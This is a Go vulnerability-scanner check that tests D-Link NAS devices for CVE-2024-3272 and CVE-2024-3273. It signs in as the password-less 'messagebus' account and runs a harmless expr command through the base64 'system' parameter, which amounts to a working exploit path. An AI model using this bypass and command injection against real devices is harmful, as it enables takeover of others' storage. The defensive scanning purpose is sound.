package apps

import (
	"bytes"
	"context"
	"encoding/base64"
	"net/http"
	"net/url"
	"strconv"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/httpx"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(DLinkNAS{}) }

const (
	ruleDLinkNASUser = "app.dlink.cve-2024-3272"
	ruleDLinkNASExec = "app.dlink.cve-2024-3273"
	dlinkNASPage     = "/cgi-bin/nas_sharing.cgi"
)

// DLinkNAS checks D-Link's NAS (DNS-320L, DNS-325, DNS-327L, DNS-340L and
// others) for nas_sharing.cgi's two flaws:
//
//   - CVE-2024-3272: it accepts the system's own messagebus account, which
//     has no password (auth_state 1; an account that doesn't exist gets 0).
//   - CVE-2024-3273: signed in so, cmd=15 runs what the system parameter
//     holds in base64, and answers its output. No shell reads it, and tabs
//     part its words: expr adds two random numbers.
//
// Validated on the DNS-320L 1.11B01 in test/labs/firmware. The DNS-320
// 2.05B08 there doesn't have the page.
type DLinkNAS struct{}

func (DLinkNAS) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.dlink-nas",
		Name: "D-Link NAS built-in account and command execution (CVE-2024-3272, CVE-2024-3273)",
		Description: "On D-Link's NAS, signs in to nas_sharing.cgi as messagebus with no password, compared with an " +
			"account that doesn't exist, and has it add two random numbers with expr.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "dlink", "nas", "device", "default-credentials", "cmdi", "rce"},
		Rules:         []string{ruleDLinkNASUser, ruleDLinkNASExec},
	}
}

func (DLinkNAS) Run(ctx context.Context, env *engine.Env) error {
	nas := false
	for _, ex := range pages(env) {
		// The sign-in page's form, or its scripts.
		nas = nas || bytes.Contains(ex.Body, []byte("/cgi-bin/login_mgr.cgi")) || bytes.Contains(ex.Body, []byte("/web/function/rc4.js"))
	}
	if !nas {
		return nil
	}
	ask := func(user, system string) *httpx.Exchange {
		q := url.Values{"user": {user}, "passwd": {""}, "cmd": {"15"}}
		if system != "" {
			q.Set("system", base64.StdEncoding.EncodeToString([]byte(system)))
		}
		ex, err := env.HTTP.Get(ctx, env.Target.ResolveReference(&url.URL{Path: dlinkNASPage, RawQuery: q.Encode()}).String())
		if err != nil || ex.Response.StatusCode != http.StatusOK {
			return nil
		}
		return ex
	}
	const accepted = "<auth_state>1</auth_state>"
	ex := ask("messagebus", "")
	if ex == nil || !bytes.Contains(ex.Body, []byte(accepted)) {
		return nil
	}
	control := ask("yw"+strings.ToLower(inject.Letters(8)), "")
	if control == nil || !bytes.Contains(control.Body, []byte("<auth_state>0</auth_state>")) {
		return nil
	}
	at := env.Target.ResolveReference(&url.URL{Path: dlinkNASPage}).String()
	ev := ex.Evidence()
	ev.Highlight = accepted
	ev.Data = map[string]string{"username": "messagebus", "shown": "nas_sharing.cgi accepted messagebus with no password, and refused an account that doesn't exist"}
	env.Emit(finding.Finding{RuleID: ruleDLinkNASUser, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: at, Method: http.MethodGet, Parameter: "user", ParameterIn: "query"}, Evidence: ev})

	x, y := inject.Number(100000000, 499999999), inject.Number(100000000, 499999999)
	command, sum := "expr\t"+strconv.Itoa(x)+"\t+\t"+strconv.Itoa(y), strconv.Itoa(x+y)
	ex = ask("messagebus", command)
	if ex == nil || !bytes.Contains(ex.Body, []byte(sum)) {
		return nil
	}
	ev = ex.Evidence()
	ev.Payload, ev.Highlight = command, sum
	ev.Data = map[string]string{"shown": "nas_sharing.cgi ran expr with two random numbers, and answered their sum, " + sum}
	env.Emit(finding.Finding{RuleID: ruleDLinkNASExec, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: at, Method: http.MethodGet, Parameter: "system", ParameterIn: "query"}, Evidence: ev})
	return nil
}
